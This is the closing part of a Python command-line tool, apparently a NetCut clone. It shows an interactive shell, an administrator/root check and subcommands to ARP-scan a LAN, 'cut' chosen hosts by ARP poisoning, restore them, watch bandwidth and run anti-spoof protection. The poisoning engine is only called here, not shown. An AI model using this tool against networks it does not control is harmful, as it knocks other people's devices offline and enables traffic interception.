            print(engine.export(args[0]))
        elif cmd in ("priority", "prio"):
            if not args:
                print("usage: priority <ip|index|all> [on|off]")
                continue
            targets = engine.resolve_targets(args[0])
            if not targets:
                print(f"no host matches {args[0]}")
                continue
            want = args[1].lower() in ("on", "yes", "1", "true") if len(args) > 1 else True
            for ip in targets:
                print(engine.set_priority(ip, want))
        elif cmd == "reset":
            engine.reset_stats()
            print("counters zeroed")
        else:
            print(f"unknown command: {cmd} (try 'help')")


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------
def _require_privilege() -> None:
    if platform.system() == "Windows":
        try:
            import ctypes

            if not ctypes.windll.shell32.IsUserAnAdmin():
                raise SystemExit("run this from an elevated terminal (Run as administrator)")
        except SystemExit:
            raise
        except Exception:
            pass
    else:
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            raise SystemExit("run as root (sudo)")


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="netcut.py",
        description="Free LAN host control: ARP scan, cut/resume, bandwidth, protection.",
    )
    parser.add_argument("--iface", help="interface name (default: route interface)")
    parser.add_argument("--cidr", help="scan range, e.g. 192.168.1.0/24")
    parser.add_argument("--oui", help="path to IEEE oui.csv for full vendor lookup")
    parser.add_argument("--interval", type=float, default=1.5, help="poison resend interval")
    parser.add_argument("--no-privilege-check", action="store_true", help=argparse.SUPPRESS)

    sub = parser.add_subparsers(dest="command")
    sub.add_parser("scan", help="scan the LAN and exit")
    cut_p = sub.add_parser("cut", help="cut one or more hosts, then wait")
    cut_p.add_argument("target")
    resume_p = sub.add_parser("resume", help="restore one or more hosts")
    resume_p.add_argument("target")
    sub.add_parser("watch", help="live bandwidth table")
    sub.add_parser("protect", help="run anti-spoof protection in the foreground")
    sub.add_parser("shell", help="interactive shell (default)")

    args = parser.parse_args()

    if not args.no_privilege_check:
        _require_privilege()

    extra_oui = load_oui_csv(args.oui) if args.oui else {}
    cfg = detect_network(args.cidr, args.iface)
    engine = Engine(cfg, interval=args.interval, oui=extra_oui)
    atexit.register(engine.shutdown)

    def _signal(_signum, _frame):
        engine.shutdown()
        raise SystemExit(0)

    for name in ("SIGINT", "SIGTERM"):
        if hasattr(signal, name):
            try:
                signal.signal(getattr(signal, name), _signal)
            except (ValueError, OSError):
                pass

    try:
        command = args.command
        if command in (None, "shell"):
            run_shell(engine)
        elif command == "scan":
            engine.scan()
            print(engine.table())
        elif command == "cut":
            engine.start_stats()
            engine.scan()
            targets = engine.resolve_targets(args.target)
            if not targets:
                raise SystemExit(f"no host matches {args.target}")
            for message in engine.poison_many(targets):
                print(message)
            print("poisoning; press ctrl+c to restore and exit")
            while not engine._stop.wait(1.0):
                pass
        elif command == "resume":
            engine.start_stats()
            engine.scan()
            targets = engine.resolve_targets(args.target)
            if not targets:
                raise SystemExit(f"no host matches {args.target}")
            if args.target.lower() in ("all", "*"):
                messages = engine.release_all()
            else:
                messages = [engine.release(ip) for ip in targets]
            for message in messages or ["nothing to resume"]:
                print(message)
        elif command == "watch":
            engine.scan()
            engine.watch()
        elif command == "protect":
            engine.resolve_gateway()
            engine.start_protect()
            print(f"protection active on {cfg.iface}; ctrl+c to stop")
            while not engine._stop.wait(1.0):
                pass
    finally:
        engine.shutdown()


if __name__ == "__main__":
    main()
